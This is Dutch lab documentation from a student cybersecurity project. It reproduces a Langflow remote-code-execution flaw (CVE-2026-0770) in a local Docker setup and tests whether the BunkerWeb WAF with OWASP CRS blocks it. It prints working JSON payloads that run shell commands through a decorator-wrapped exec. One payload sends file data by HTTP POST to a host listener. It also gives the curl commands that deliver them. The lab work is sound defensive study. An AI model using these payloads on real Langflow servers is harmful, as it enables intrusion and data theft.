# Langflow CVE-2026-0770 met BunkerWeb als WAF: labo-documentatie

Persoon 1 (technische opzet, exploit en WAF-test). Deze tekst is de basis voor het verslag van persoon 2 en het demo-script van persoon 3.

## 1. Doel

Volgens opdracht 5 (end-to-end demo) de kwetsbare applicatie aanvallen op de eigen opstelling, en aantonen of BunkerWeb de aanval kan tegenhouden. De aanval loopt altijd via de aanvaller, dan BunkerWeb, dan de kwetsbare applicatie. Exfiltratie gaat terug naar de aanvaller.

Alles draait lokaal op de labomachine. Langflow is niet rechtstreeks bereikbaar vanaf de host.

## 2. Architectuur

```
  AANVALLER (host, 127.0.0.1)
  |  1. Recon / Initial Access / Execution: HTTP POST via 127.0.0.1:8080, Host: lab.local
  v
+-----------------------------+   Docker-netwerk bw-services (10.20.30.0/24)
| bunkerweb-lab               |   +-----------------------------------------+
| BunkerWeb all-in-one 1.6.8  |-->| langflow-lab  (Langflow 1.2.0, kwetsbaar)|
| ModSecurity + OWASP CRS     |   |  geen poort naar de host                 |
+-----------------------------+   +-----------------------------------------+
                                       |
  2. Exfiltratie: HTTP POST naar host.docker.internal:9000 (via de Langflow-RCE)
                                       v
                          AANVALLER (host, 127.0.0.1:9000)
                          exfil/listener.py, bewaart ontvangen data in exfil/ontvangen/
```

Wat er in de compose staat:
- `bunkerweb`: enige service met een gepubliceerde poort, `127.0.0.1:8080`.
- `langflow`: geen gepubliceerde poort. `extra_hosts: host.docker.internal:host-gateway` zodat de applicatie de exfiltratie-listener op de host kan bereiken.
- Netwerk `bw-services`, vast subnet `10.20.30.0/24`.

## 3. Versies

| Component | Versie | Bron |
|---|---|---|
| Langflow | `langflowai/langflow:1.2.0` | Docker Hub |
| BunkerWeb | `bunkerity/bunkerweb-all-in-one:1.6.8` | Docker Hub |
| OWASP CRS | 4.23.0 (in BunkerWeb ingebakken) | uit de logs |
| Python (listener, host) | 3.14 | `/c/Python314/python` |
| Docker | 29.10.1, Compose v5.8.1, Linux-containers | `docker --version` |

Getroffen versies (CVE-2026-0770): de bronnen lopen uiteen. ProjectDiscovery zegt "< 1.3.0", Kodem zegt "<= 1.7.3". Versie 1.2.0 valt in beide lezingen. Dit moet nog tegen de officiele Langflow-advisory gecontroleerd worden.

## 4. Opzet (reproduceerbaar)

Vereisten: Docker Desktop in Linux-modus, PowerShell of Git Bash, Python op de host.

1. Start de exfiltratie-listener op de host (aparte terminal, blijft lopen):
   ```powershell
   cd C:\Users\yorbe\Desktop\cybersecurity-advanced-lab5\LangflowLab
   python exfil\listener.py
   ```
2. Start de stack (andere terminal):
   ```powershell
   docker compose up -d
   ```
3. Wacht tot BunkerWeb klaar is. Zolang de config genereert, geeft BunkerWeb een pagina met de titel "Generating..." en HTTP 200. Dat is geen echte proxy-respons. Wacht tot de health 200 is en de body niet "Generating" bevat.
   ```powershell
   curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" http://127.0.0.1:8080/health
   ```

Belangrijke instellingen in `docker-compose.yml`:
- `lab.local_REVERSE_PROXY_HOST: "http://langflow:7860"`: stuurt verkeer voor `lab.local` door naar Langflow.
- `USE_MODSECURITY: "yes"` en `USE_MODSECURITY_CRS`: WAF aan, en de OWASP-regels aan of uit (zie sectie 7).
- `extra_hosts` op `langflow`: nodig voor de exfiltratie naar de host.
- Vast subnet `10.20.30.0/24`: zonder dit faalde de netwerkaanmaak, omdat Docker geen vrije adresruimte meer had.

## 5. Flow van de aanval

| MITRE-fase | Wat we doen | Resultaat |
|---|---|---|
| Reconnaissance | Het endpoint `/api/v1/validate/code` bereikbaar controleren via de proxy met een neutrale request. | `{"imports":..., "function":...}`: het endpoint leeft. |
| Resource Development | Payload voorbereiden: de code in een decorator, zodat `exec` draait bij het definieren van de functie. | Payload-JSON, zie sectie 6. |
| Initial Access | Payload zonder login via BunkerWeb naar het endpoint sturen. | CRS aan: 403, geblokkeerd. CRS uit: doorgelaten. |
| Execution | De code wordt in de Langflow-container uitgevoerd. | Met CRS uit: `uid=1000(user) gid=0(root)` in `/tmp/bewijs.txt`. |
| Exfiltration | De RCE maakt testdata aan (`NEP-TESTDATA-001`) en stuurt die via POST naar de host-listener. | Listener ontvangt `NEP-TESTDATA-001`. |

## 6. Hoe de kwetsbaarheid werkt

Het endpoint `/api/v1/validate/code` ontvangt Python-code in JSON en valideert die. Die validatie voert de code uit om imports en functies te controleren. Er is geen authenticatie en geen sandboxing. Daardoor kan elke netwerkgebruiker die het endpoint bereikt willekeurige Python uitvoeren.

De payload plaatst de code in een decorator. Een decorator wordt uitgevoerd op het moment dat de functie gedefinieerd wordt, dus `exec` draait zonder dat de functie aangeroepen wordt.

**6a. Bewijs van uitvoering (ongevaarlijk):**
```json
{"code":"@exec(\"import os;os.system('id > /tmp/bewijs.txt')\")\ndef f(): pass","exec_globals":{}}
```
Schrijft alleen de uitvoer van `id` naar een bestand. De response bevat die uitvoer niet. Het resultaat `'NoneType' object is not callable` is normaal: de exec is wel gelukt.

**6b. Exfiltratie-bewijs (neptestdata):**
```json
{"code":"@exec(\"import urllib.request as u;open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001');u.urlopen(u.Request('http://host.docker.internal:9000/upload', data=open('/tmp/dummy.txt','rb').read(), method='POST'))\")\ndef f(): pass","exec_globals":{}}
```
De container heeft geen `curl` of `wget`, dus de POST gebeurt met `urllib` in Python.

Eerste test die niet werkte: `os.popen("id").read()` als module-level code. De validator voert module-level code niet uit op de manier die we verwachtten. De decorator-variant werkt wel.

## 7. Resultaten

| Test | Route | CRS | HTTP | Resultaat |
|---|---|---|---|---|
| Health | BunkerWeb | aan | 200 | Proxy werkt |
| Neutrale request `x = 1` | BunkerWeb | aan | 200 | Endpoint bereikbaar |
| Uitvoering-bewijs (6a) | Langflow direct (binnen netwerk, controle) | n.v.t. | 200 | `uid=1000(user) gid=0(root)` in `/tmp/bewijs.txt` |
| Uitvoering-bewijs (6a) | BunkerWeb | aan | 403 | Geblokkeerd, geen bestand |
| Uitvoering-bewijs (6a) | BunkerWeb | uit | 200 | Doorgelaten, `uid=1000(user) gid=0(root)` |
| Exfiltratie (6b) | BunkerWeb | aan | 403 | Geblokkeerd, geen dummy-bestand, niets ontvangen |
| Exfiltratie (6b) | BunkerWeb | uit | 200 | Dummy aangemaakt, `NEP-TESTDATA-001` ontvangen op de host-listener |

WAF-regels die afgingen bij de geblokkeerde request (uit de logs):
- `933160`: PHP Injection Attack, High-Risk PHP Function Call Found (`popen`, `os.system` in `ARGS:json.code`).
- `930120`: OS File Access Attempt.
- `949110`: Inbound Anomaly Score Exceeded (totaal 5), de drempel die de 403 geeft.

Conclusie: de standaard OWASP CRS-regels van BunkerWeb blokkeren deze twee specifieke payloads, zowel uitvoering als exfiltratie. Zonder die regels gaat de volledige keten door. Bypasses van de CRS-regels zijn niet getest, dus we claimen niet dat BunkerWeb de aanval in het algemeen tegenhoudt.

Noot bij het resultaat: de listener heeft in het CRS-uit-geval twee keer 16 bytes ontvangen. Dat komt doordat de readiness-loop de payload ook al een keer verstuurde. Dat is geen aparte exfiltratie.

## 8. Reproduceren van de volledige keten

De payloads staan in de map `LangflowLab\payloads\`: `uitvoering.json` (sectie 6a) en `exfiltratie.json` (sectie 6b).

```powershell
# 1. Listener op de host (aparte terminal)
python exfil\listener.py

# 2. Aanval via BunkerWeb, met CRS aan: verwacht 403
curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://127.0.0.1:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie.json"

# 3. Zet USE_MODSECURITY_CRS op "no" in docker-compose.yml, start bunkerweb opnieuw
docker compose up -d bunkerweb
#    wacht op health 200 en een body zonder "Generating"

# 4. Zelfde aanval, nu door: verwacht 200 en de ontvangen data
curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://127.0.0.1:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie.json"
dir exfil\ontvangen

# 5. Zet USE_MODSECURITY_CRS terug op "yes" en herstart bunkerweb
```

Let op: wacht op de health voordat je een resultaat leest, anders krijg je een vals 200.

## 9. Opruimen

```powershell
docker compose down -v
```
Stop ook de listener in zijn terminal (Ctrl+C). `-v` verwijdert de volumes met de BunkerWeb-config en de Langflow-data.

## 10. Open punten

- Versiecontrole: de getroffen versies tegen de officiele Langflow-advisory nalezen.
- Eigen ModSecurity-regel: niet nodig met de standaard CRS, want die blokkeert al. Een eigen regel wordt pas relevant als we een bypass vinden die CRS mist. Dat is niet onderzocht.
- Onderwijsafspraak: de docent bevestigen dat een Langflow-container en BunkerWeb als lab mogen worden gebruikt.
- Opruimen: `exfil/ontvangen/ontvangen-20261205-222808.txt` (4 bytes) is een testbericht van de listener-check en mag weg. Dat kon ik niet verwijderen, omdat de veiligheidscheck de verwijderopdracht blokkeerde.
